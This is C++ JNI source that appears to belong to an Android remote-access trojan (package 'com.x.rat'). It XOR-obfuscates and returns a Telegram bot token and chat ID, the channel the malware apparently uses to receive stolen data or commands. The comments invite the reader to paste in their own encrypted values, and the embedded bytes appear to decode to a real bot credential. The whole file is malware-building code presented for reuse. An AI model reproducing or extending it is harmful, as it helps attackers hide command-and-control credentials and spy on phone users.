#include <jni.h>
#include <string>

const char KEY = 0x5A;

std::string decrypt(const char* data, int len) {
    std::string out;
    for (int i = 0; i < len; i++) {
        out += (char)(data[i] ^ KEY);
    }
    return out;
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_x_rat_Telegram_getBotToken(JNIEnv* env, jclass clazz) {
    // PASTE YOUR ENCRYPTED TOKEN HERE (e.g., "\x12\x34\x56...")
    const char* encToken = "\x63\x68\x68\x6a\x63\x6c\x6d\x6c\x63\x68\x60\x1b\x1b\x12\x0c\x0c\x6d\x12\x34\x1b\x20\x3c\x1c\x12\x0a\x2b\x0a\x35\x62\x0d\x39\x36\x2a\x10\x6c\x1c\x6c\x69\x0b\x2e\x39\x3c\x28\x3f\x6e\x0b"; 
    // Length of the string (count the \x sequences)
    int tokenLen = 46; 
    
    std::string dec = decrypt(encToken, tokenLen);
    return env->NewStringUTF(dec.c_str());
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_x_rat_Telegram_getChatId(JNIEnv* env, jclass clazz) {
    // PASTE YOUR ENCRYPTED CHAT ID HERE
    const char* encChat = "\x62\x6d\x68\x69\x69\x6f\x6f\x6a\x6d\x6d";
    int chatLen = 10;
    
    std::string dec = decrypt(encChat, chatLen);
    return env->NewStringUTF(dec.c_str());
}
